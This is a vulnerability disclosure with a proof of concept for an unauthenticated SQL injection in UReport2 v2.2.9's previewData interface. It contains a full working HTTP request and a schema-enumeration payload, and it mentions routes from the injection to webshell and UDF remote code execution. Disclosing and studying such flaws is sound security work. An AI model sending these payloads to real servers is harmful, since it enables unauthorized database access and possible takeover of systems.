**The `/ureport/datasource/previewData` data preview interface in UReport2 v2.2.9 and earlier is accessible without authentication. Due to the lack of effective filtering and validation of incoming SQL statements, it contains a critical arbitrary SQL injection vulnerability. An attacker can execute arbitrary SQL commands directly through this interface by constructing malicious HTTP requests. This not only leads to the leakage of sensitive database information but also enables Remote Code Execution (RCE) via methods such as writing WebShells or MySQL UDF privilege escalation in cases of improper database permission configurations (e.g., having write permissions or the ability to call specific system functions).**

# Reproduce the vulnerability:

## Set up the UReport2.2.9 environment:

![image-20260317171813927](image/image-20260317171813927.png)

## Use the local built-in database:

![image-20260317172014186](image/image-20260317172014186.png)

![image-20260317172028739](image/image-20260317172028739.png)

## Add  dataset: 

![image-20260317172059965](image/image-20260317172059965.png)

## Execute arbitrary SQL statements:

![image-20260317172146093](image/image-20260317172146093.png)

![image-20260317172148588](image/image-20260317172148588.png)

# poc:



POST /ureport/datasource/previewData HTTP/1.1
Host: 172.17.10.33
Content-Length: 120
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36 Edg/144.0.0.0
Accept: */*
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Origin: http://172.17.10.33
Referer: http://172.17.10.33/ureport/designer
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6
Connection: keep-alive

sql=select+version()&type=buildin&parameters=%5B%5D&name=%E6%9C%AC%E5%9C%B0%E5%86%85%E7%BD%AE%E6%95%B0%E6%8D%AE%E6%BA%90



![image-20260317182851322](image/image-20260317182851322.png)

## View all databases:

sql=select+schema_name+from+information_schema.schemata&type=buildin&parameters=%5B%5D&name=%E6%9C%AC%E5%9C%B0%E5%86%85%E7%BD%AE%E6%95%B0%E6%8D%AE%E6%BA%90

![image-20260317182743068](image/image-20260317182743068.png)



